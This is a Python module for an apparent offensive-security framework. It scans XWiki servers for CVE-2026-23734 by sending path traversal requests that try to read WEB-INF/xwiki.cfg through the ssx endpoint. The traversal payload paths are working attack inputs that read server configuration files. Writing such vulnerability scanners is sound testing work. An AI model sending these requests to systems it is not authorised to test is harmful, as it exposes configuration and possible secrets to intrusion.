#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""XWiki ssx/jsx resource path traversal (CVE-2026-23734)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_PATHS = (
    "/xwiki/bin/ssx/Main/WebHome?resource=/../../WEB-INF/xwiki.cfg&minify=false",
    "/bin/ssx/Main/WebHome?resource=/../../WEB-INF/xwiki.cfg&minify=false",
)


class Module(Scanner, Http_client):
    __info__ = {
        "name": "XWiki CVE-2026-23734 path traversal detect",
        "description": (
            "Detects CVE-2026-23734: ssx endpoint returns WEB-INF/xwiki.cfg "
            "fragments via crafted resource parameter."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-23734",
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-23734",
            "https://github.com/xwiki/xwiki-commons/security/advisories/GHSA-xq3r-2qv5-vqqm",
        ],
        "tags": ["web", "scanner", "xwiki", "lfi", "cve-2026-23734", "kev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 3,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals", "exploit_paths"],
        },
    }

    def _xwiki_surface(self) -> bool:
        r = self.http_request("GET", "/", allow_redirects=False)
        return bool(r and int(r.status_code or 0) == 200 and "xwiki" in (r.text or "").lower())

    def _cfg_leak(self, body: str, content_type: str) -> bool:
        if "text/css" not in (content_type or "").lower():
            return False
        b = body or ""
        return (
            "xwiki.encoding=" in b
            and "xwiki.plugins=" in b
            and "com.xpn.xwiki.plugin.skinx" in b
        )

    def run(self):
        if not self._xwiki_surface():
            return False
        for path in _PATHS:
            r = self.http_request("GET", path, allow_redirects=False)
            if not r or int(r.status_code or 0) != 200:
                continue
            if self._cfg_leak(r.text or "", str(r.headers.get("Content-Type", ""))):
                self.set_info(
                    severity="critical",
                    cve="CVE-2026-23734",
                    reason="XWiki ssx resource traversal exposes xwiki.cfg",
                    path=path.split("?")[0],
                    confidence="high",
                )
                return True
        return False